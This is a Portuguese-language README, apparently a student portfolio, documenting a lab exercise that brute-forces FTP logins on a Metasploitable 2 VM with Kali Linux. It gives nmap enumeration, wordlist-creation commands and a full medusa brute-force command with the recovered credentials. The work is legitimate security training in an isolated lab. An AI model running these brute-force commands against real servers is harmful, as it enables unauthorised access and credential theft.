# 🚀 Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

## 📖 Sobre o projeto
Este projeto foi desenvolvido para praticar e
fixar aprendizados sobre Cibersegurança no que tange
a exploração de ambientes vulneráveis como Metasploitable 2 e DVWA
simulando cenários de ataque de força bruta e exercitando medidas
de prevenção.

## 🛠️ Tecnologias utilizadas
- Virtual Box oracle
- Kali Linux
- Metasploitable 2
- Medusa

## 🎯 Objetivo
- Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB);
- Utilizar o Kali Linux e o Medusa para auditoria de segurança em ambiente controlado;
- Documentar processos técnicos de forma clara e estruturada;
- Reconhecer vulnerabilidades comuns e propor medidas de mitigação;
- Utilizar o GitHub como portfólio técnico para compartilhar documentação e evidências.
  
## ⚙️ Configurar o Ambiente de teste

- Baixar e Instalar Virtual Box Oracle - https://www.virtualbox.org/wiki/Downloads
- Criar/ Configurar duas Virtual Machine com rede interna host only:
  - Kali Linux - https://www.kali.org/get-kali/#kali-platforms
  - Metasploitable2 - https://sourceforge.net/projects/metasploitable/

## 🕵️‍♂️ Execução do projeto
- Auditar um servidor Ftp visando identificar sua vulnerabilidade:
  - usar o comando **Ping -c 3  192.168.56.102** (este IP é da máquina alvo no caso o Metasploitable2)
  - Descobrir os serviços que estão ativos (enumeração) para isso executar o comando **Nmap -sV -p 21,22,80,454,139 192.168.56.102**
    
    | Parâmetro	   |     Significado |
    |--------------|-----------------|
    | nmap	       | Executa o scanner de rede.|
    | -sV	         | Tenta identificar os serviços e suas versões.|
    |-p	           | Especifica quais portas serão verificadas. |
    |21,22,80,454,139	|Portas TCP selecionadas. |    
    | 192.168.56.102 |	Endereço IP do dispositivo analisado. |

    |Porta	| Protocolo|  Função |
    |-------|----------|-------- |	
    | 21	| FTP	   | Transferência de arquivos entre computadores e servidores. |
    | 22	| SSH	   | Acesso remoto seguro a computadores e servidores. |
    | 80	| HTTP	   | Acesso a sites e aplicações web sem criptografia HTTPS. |
    | 445	| SMB	   | Compartilhamento de arquivos e impressoras, principalmente no Windows.|
    | 139	| NetBIOS  | Comunicação e compartilhamento de arquivos em redes Windows, especialmente sistemas antigos.|

    - O resultado do **nmap** identificou que todas as portas exceto a 445 estão abertas. Para confirmar que a porta 21 esta aberta executar:
      - **ftp 192.168.56.102** (IP do servidor a ser auditado)
        - O comando **ftp** confirmou que a porta 21 está aberta, mas o login e a senha são desconhecidos:
        - 
              Connected to 192.168.56.102.
              220 (vsFTPd 2.3.4)|
              **Name (192.168.56.102:claudio):** 
              331 Please specify the password. 
              **Password:** 
          
      - Um ataque de força bruta será necessário para descobrir login e senha.

- Criação arquivos de usuários e senhas:
  - Para criação do arquivo de usuarios usar o comando **echo -e "user\nmsfadmin\nadmin\nroot" > users.txt**
  - Para criação do arquivo de senhas usar o comando **echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt** 

- Ataque de força utilizando a ferramenta **medusa** via ftp utilizando os arquivos usuarios e senhas criadas:
       - ** medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6**

  A mensagem a seguir mostra o usuário e a senha de acesso ao servidor ftp:

     027-01-02 12:18:40 ACCOUNT FOUND: **[ftp]** Host: **192.168.56.102** User: **msfadmin** Password: **msfadmin** [SUCCESS]

  
## 👨‍💻 Autor
Desenvolvido por Claudio Salve.
